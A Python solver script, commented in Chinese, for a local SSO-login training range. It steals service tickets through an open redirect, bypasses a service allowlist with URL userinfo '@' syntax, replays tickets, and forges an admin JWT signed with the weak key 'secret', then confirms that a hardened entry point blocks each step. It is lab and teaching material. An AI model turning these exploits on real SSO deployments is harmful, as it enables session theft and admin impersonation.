#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
probe.py：按真实黑盒测试顺序把 sso-login 的 5 关打一遍
==================================================================
顺序刻意模仿「刚拿到登录页」时的思路：
  1. 看响应头 / 表单隐藏字段 → 判断是统一认证，找到 service 回调参数
  2. 看 HTML 注释 → 拿测试账号，正常登录走通一遍
  3. service 改成外部地址 → 开放重定向，ST 外带
  4. 换个「加固」入口，试白名单前缀绕过（URL userinfo 的 @ 语法）
  5. 同一个 ST 用两次 → 重放
  6. 解 JWT payload → 弱密钥离线伪造 admin
  7. 打修复对照入口，确认三种漏洞都被堵住

全部标准库。用法：
  python3 probe.py                             默认打 127.0.0.1:8766
  python3 probe.py http://127.0.0.1:8888       指定目标
"""

import base64
import hashlib
import hmac
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8766"
APP_SERVICE = BASE + "/app/"


# ---------------------------------------------------------------------------
# HTTP 小工具：带/不带重定向跟随、cookie、表单 POST
# 不跟随重定向是为了看清 302 的 Location，那是开放重定向的直接证据
# ---------------------------------------------------------------------------
class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


FOLLOW = urllib.request.build_opener()
NOFOLLOW = urllib.request.build_opener(NoRedirect)


def http(path, data=None, cookie=None, follow=True):
    url = path if path.startswith("http") else BASE + path
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    if data is not None:
        data = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data, headers=headers)
    try:
        with (FOLLOW if follow else NOFOLLOW).open(req, timeout=5) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        # 302 被 NoRedirect 拦下时会以 HTTPError 抛出，Location 还在 headers 里
        return e.code, dict(e.headers), e.read().decode("utf-8", "ignore")


def show(tag, text, limit=320):
    text = re.sub(r"\s+", " ", text).strip()
    print("  %s %s" % (tag, text[:limit] + ("..." if len(text) > limit else "")))


def ticket_from(location):
    q = urllib.parse.parse_qs(urllib.parse.urlsplit(location).query)
    return q.get("ticket", [""])[0]


def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def b64u_decode(text):
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def login(entry, service, username, password, follow=False):
    return http(
        entry,
        data={"username": username, "password": password, "service": service},
        follow=follow,
    )


# ---------------------------------------------------------------------------
print("=" * 68)
print(" sso-login 统一认证靶场 · 按黑盒顺序探测  ->  %s" % BASE)
print("=" * 68)

# ---- 第 1 步：识别架构 -------------------------------------------------------
print("\n[侦察] 拿到登录页，先判断这是什么系统")
code, headers, body = http("/", follow=False)
print("  GET / -> %d  Location: %s" % (code, headers.get("Location")))
print("  指纹 X-Powered-By: %s" % headers.get("X-Powered-By", "(none)"))
login_url = headers.get("Location", "/login")
code, headers, body = http(login_url)
svc_in_form = re.search(r'name="service" value="([^"]+)"', body)
print("  表单里藏了 service 参数：%s" % (svc_in_form.group(1) if svc_in_form else "未找到"))
m = re.search(r"guest\s*/\s*(guest\d+)", body)
guest_pwd = m.group(1) if m else "guest123"
show("HTML 注释泄露账号", "guest / " + guest_pwd)

# ---- L1：正常登录走一遍 -----------------------------------------------------
print("\n[L1] 正常登录，理解 service -> ST -> JWT 的完整链路")
code, headers, body = login("/login", APP_SERVICE, "guest", guest_pwd)
loc = headers.get("Location", "")
st_ok = ticket_from(loc)
print("  POST /login -> %d  Location: %s" % (code, loc[:120]))
code, headers, body = http(
    "/serviceValidate?" + urllib.parse.urlencode({"service": APP_SERVICE, "ticket": st_ok})
)
info = json.loads(body)
token = info.get("token", "")
print("  换票结果：user=%s role=%s token前24位=%s..." % (info.get("user"), info.get("role"), token[:24]))
code, headers, body = http("/app/", cookie="sso_token=" + token)
show("访问业务系统", body)

# ---- L2：开放重定向 ---------------------------------------------------------
print("\n[L2] service 改成外部地址：登录后的 ST 会不会跟着跳过去？")
evil = BASE + "/evil/capture"
code, headers, body = login("/login", evil, "guest", guest_pwd)
loc = headers.get("Location", "")
st_stolen = ticket_from(loc)
print("  POST /login(service=攻击者地址) -> %d" % code)
print("  Location: %s" % loc[:150])
code, headers, body = http(loc)
show("攻击者站点收到", body)

# ---- L3：白名单前缀绕过 -----------------------------------------------------
print("\n[L3] 换加固入口 /login2，先确认直接写外域会被拦")
code, headers, body = login("/login2", "http://evil.example/capture", "guest", guest_pwd)
show("外域被拒", body)
print("  用 URL userinfo 语法骗前缀：service = BASE@BASE/evil/capture")
bypass = BASE + "@" + BASE.split("//", 1)[1] + "/evil/capture"
code, headers, body = login("/login2", bypass, "guest", guest_pwd)
loc = headers.get("Location", "")
print("  POST /login2 -> %d  Location: %s" % (code, loc[:150]))
# urllib 的 Request.host 不剥 userinfo（会把 @ 前的东西当 hostname），浏览器会剥。
# 所以这里按浏览器的真实行为，手工还原出实际请求的路径和 query。
u = urllib.parse.urlsplit(loc)
actual = BASE + u.path + ("?" + u.query if u.query else "")
print("  浏览器实际请求：%s" % actual[:150])
code, headers, body = http(actual)
show("攻击者站点收到", body)

# ---- L4：票据重放 -----------------------------------------------------------
print("\n[L4] 同一个 ST 连换两次身份（正常应该第二次失效）")
# 重新登录拿一张干净的 ST，这样「第一次成功 / 第二次仍成功」的对比才清楚
code, headers, body = login("/login", APP_SERVICE, "guest", guest_pwd)
st_ok = ticket_from(headers.get("Location", ""))
for i in (1, 2):
    code, headers, body = http(
        "/serviceValidate?"
        + urllib.parse.urlencode({"service": APP_SERVICE, "ticket": st_ok})
    )
    try:
        obj = json.loads(body)
        show("第%d次" % i, "HTTP %d · %s" % (code, json.dumps(obj, ensure_ascii=False)))
    except Exception:
        show("第%d次" % i, "HTTP %d · %s" % (code, body))

# ---- L5：JWT 弱密钥 ---------------------------------------------------------
print("\n[L5] 解出 JWT payload，用弱密钥离线伪造 admin")
try:
    h, p, s = token.split(".")
    print("  header : %s" % b64u_decode(h).decode())
    print("  payload: %s" % b64u_decode(p).decode())
except Exception as e:
    print("  token 解析失败：%s" % e)
fake_payload = {"sub": "admin", "role": "admin", "iss": "seclab-sso"}
fp = b64u(json.dumps(fake_payload, separators=(",", ":")).encode())
fh = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
fs = b64u(hmac.new(b"secret", (fh + "." + fp).encode(), hashlib.sha256).digest())
fake = fh + "." + fp + "." + fs
code, headers, body = http("/app/admin", cookie="sso_token=" + fake)
show("伪造 admin 进管理页", body)
code, headers, body = http("/app/admin?hardened=1", cookie="sso_token=" + fake)
show("对照：强密钥校验", "HTTP %d · %s" % (code, body))

# ---- 修复对照 ---------------------------------------------------------------
print("\n[对照] /login3：严格白名单 + 一次性票据 + 强密钥")
code, headers, body = login("/login3", bypass, "guest", guest_pwd)
show("@ 绕过打修复入口", "HTTP %d · %s" % (code, body))
code, headers, body = login("/login3", APP_SERVICE, "guest", guest_pwd)
st_fixed = ticket_from(headers.get("Location", ""))
print("  正常登录拿到 ST：%s" % st_fixed[:24])
for i in (1, 2):
    code, headers, body = http(
        "/serviceValidate?"
        + urllib.parse.urlencode(
            {"service": APP_SERVICE, "ticket": st_fixed, "hardened": "1"}
        )
    )
    obj = json.loads(body)
    show("第%d次换票" % i, "HTTP %d · %s" % (code, json.dumps(obj, ensure_ascii=False)[:200]))

print("\n" + "=" * 68)
print(" 探测结束。FLAG：")
print("  L1 正常登录    flag{sso_first_login_smoke_test}")
print("  L2 开放重定向  flag{open_redirect_steals_service_ticket}")
print("  L3 白名单绕过  flag{allowlist_prefix_bypass_via_userinfo}")
print("  L4 票据重放    flag{service_ticket_never_consumed}")
print("  L5 JWT 弱密钥  flag{weak_jwt_secret_admin_impersonation}")
print("=" * 68)
